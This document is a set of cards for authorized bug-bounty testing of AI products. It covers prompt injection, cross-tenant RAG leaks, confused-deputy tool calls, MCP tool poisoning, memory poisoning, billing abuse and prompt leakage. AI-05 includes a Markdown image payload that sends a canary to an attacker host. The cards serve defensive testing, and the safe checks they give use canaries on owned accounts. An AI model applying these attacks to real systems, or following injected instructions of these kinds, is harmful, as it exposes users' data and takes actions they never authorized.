# AI / LLM / RAG & Agentic Hacking Patterns — VDP

Authorized VDP/BBP pattern cards for AI-native SaaS, copilots, RAG, agents, and MCP connectors. Always treat context and model output as untrusted.

### AI-01 — Direct & Indirect Prompt Injection
Keywords: prompt injection, indirect injection, untrusted data, data vs instruction, system override, rag poisoning, ticket, email, ocr, pdf.
- **Sources (indirect > direct):** support tickets, inbound emails, fetched web pages, shared docs/wikis, PR/issue comments, transcripts, CRM notes, resumes/PDFs, filenames/metadata, calendar invites.
- **High-impact goals:** unintended tool calls, private/cross-tenant data exfil, persistent memory poisoning, deceptive links in automated workflows (skip trivial wording jailbreaks).
- **Invariant & safe check:** untrusted data never triggers state-changing authority. Place a benign canary instruction in an owned ticket/doc and prove a concrete cross-boundary action or canary leak.

### AI-02 — RAG Cross-Tenant Isolation & ACL Desync
Keywords: rag, vector db, embedding, chunk, tenant_id, metadata filter, acl desync, stale index, semantic cache, citation bola, cross_tenant.
- **Signals:** `/rag`, `/retrieve`, `/search`, `/knowledge`, `/ingest`, `/sync`, `namespace`, `collection_id`, `vector_store_id`, `filter`, `document_ids`, `top_k`, `citations`, `sources`.
- **Checks:** missing server-side `tenant_id`/`org_id` pre-filter on vector search; **ACL desync** (revoked/soft-deleted doc still indexed and surfaced); client-controlled `namespace`/`collection_id`/`filter`/`document_ids`; shared semantic cache leaking User A's answer to User B; citation/preview BOLA leaking `doc_id` or `signed_url`.
- **Safe check:** Org A uploads synthetic `CANARY_ORGA_<rand>` in a private/revoked doc; Org B queries semantically and inspects text + raw JSON citations.

### AI-03 — Excessive Agency, Tool-Calling & Confused Deputy
Keywords: excessive agency, tool calling, function calling, agent, confused deputy, hitl bypass, argument injection, service account, delegated auth.
- **Checks:** *God-mode execution* (agent calls backend with service-account token instead of user's scoped JWT/RBAC -> BOLA/BFLA via chat); unvalidated tool args (`url`, `user_id`, `sql`, `path`, `email_to`, `amount`) reaching sinks; HITL confirmation bypass (alternate/chained tool, read-tool side effect, mutated args post-preview); REST vs agent endpoint AuthZ skew.
- **Invariant & safe check:** LLM is never an authz boundary; enforce per-user delegated AuthZ + arg allowlists + out-of-band confirmation. Test strictly against owned test records/callback listener.

### AI-04 — MCP, Connectors, Plugins & Multi-Agent (A2A)
Keywords: mcp, model context protocol, connector, plugin, oauth scope, tool poisoning, tool shadowing, rug pull, a2a, multi_agent, delegation.
- **Signals:** `mcp_server`, `mcp_url`, `connector_id`, `plugin`, `tool_registry`, `oauth`, `scopes`, `agent_id`, `handoff`, `sub_agent`.
- **Checks:** over-scoped shared OAuth connectors (admin connects Slack/Drive/GitHub; low-priv members inherit write access via chat); tool docstring poisoning & name shadowing; **A2A trust confusion** (Agent A passes untrusted data to privileged Agent B); remote MCP URL SSRF / token passthrough mismatch across tenants; post-approval schema drift ("rug pull").
- **Safe check:** owned sandbox MCP/webhook server and owned workspace integrations only.

### AI-05 — Improper Output Handling & Downstream Sinks
Keywords: improper output handling, markdown exfil, xss, svg, ssrf, pdf, sql injection, csv injection, formula injection, zero_click.
- **Checks:** zero-click Markdown/HTML image auto-fetch (`![x](https://attacker/?d=<canary>)`) or image-proxy exfil; stored/reflected XSS via unsanitized HTML/SVG/Markdown (`dangerouslySetInnerHTML`) in shared chats/tickets; LLM output piped raw into SQL, shell/eval, HTML-to-PDF (SSRF/LFI), or email templates; CSV/XLSX formula injection in exported summaries.
- **Invariant & safe check:** treat LLM output as untrusted input (encode/sanitize, strict CSP, disable untrusted external image auto-load, parameterize sinks). Canary listener only.

### AI-06 — Persistent Memory & AI Artifact BOLA
Keywords: memory poisoning, long_term_memory, thread_id, assistant_id, run_id, file_id, conversation_id, idor, cross_session.
- **Signals:** `thread_id`, `conversation_id`, `assistant_id`, `agent_id`, `run_id`, `file_id`, `memory_id`, `shared_instructions`.
- **Checks:** indirect injection persisting a malicious rule in long-term memory after the source doc is deleted; low-priv member modifying shared workspace memory/instructions read by Admin; BOLA on `thread_id`, `run_id` (tool traces/args), uploaded `file_id`, or `assistant_id`.
- **Safe check:** prove persistence in a brand-new clean chat on owned account, or read synthetic canary artifact across 2 owned accounts.

### AI-07 — AI Business Logic, Metering & API Parameter Abuse
Keywords: model override, max_tokens, reasoning_effort, role system, mass assignment, stream cancel, billing bypass, byok, quota evasion.
- **Signals:** `model`, `max_tokens`, `reasoning_effort`, `temperature`, `stream`, `messages`, `role`, `system`, `developer`, `instructions`, `api_key`, `byok`, `credits`.
- **Checks:** free tier swapping `model`/`reasoning_effort`/`max_tokens` to paid tier; BOPLA injecting `{"role":"system"}`, `developer`, or `instructions`; aborting `stream: true` skipping final token metering; recursive tool/agent loops or batch/eval routes outside credit limits; cloning workspace to reset credits; `/chat` policy missing on `/completions`, `/voice`, `/batch`, or mobile API; BYOK key leak or `baseUrl` SSRF.
- **Safe check:** **no Denial-of-Wallet/floods!** Prove with 1 single request (paid model accepted, `role: system` honored, or 1 aborted stream unchanged balance).

### AI-08 — System Prompt, Tool Schema & Trace Leakage
Keywords: system prompt leak, secret leak, tool schema, sse, trace, debug, reasoning, api key, internal endpoint.
- **Signals:** `tool_calls`, `reasoning`, `thinking`, `citations`, `debug`, `trace`, `metadata`, SSE/WebSocket chunks.
- **Triage note:** bare system prompt text (no secrets/PII/URLs/bypass) is usually **Informative / Low**. Escalate only when leaking hardcoded keys, tenant data, internal SQL/API schemas, or hidden tools enabling chaining into AI-02/03/07. Always inspect raw SSE/WS JSON frames, not just rendered UI bubbles.

### AI-09 — Multimodal, Hidden Context & Retrieval Ranking Attacks
Keywords: multimodal, hidden text, pdf metadata, white text, ocr, audio transcript, ranking manipulation, keyword stuffing, json truncation.
- **Checks:** hidden instructions in PDF comments, white-on-white text, HTML `aria-label`/`display:none`, image EXIF/OCR, or meeting audio transcripts processed by copilots; RAG keyword stuffing pushing attacker chunk into top-k over legitimate policy docs; forced structured-output JSON truncation or type coercion confusing downstream validators; guardrail skew across languages/encodings/modalities (image/audio vs text).
- **Safe check:** synthetic test PDF/image/transcript on own test workspace demonstrating unintended behavior or bypass on own canary resource.
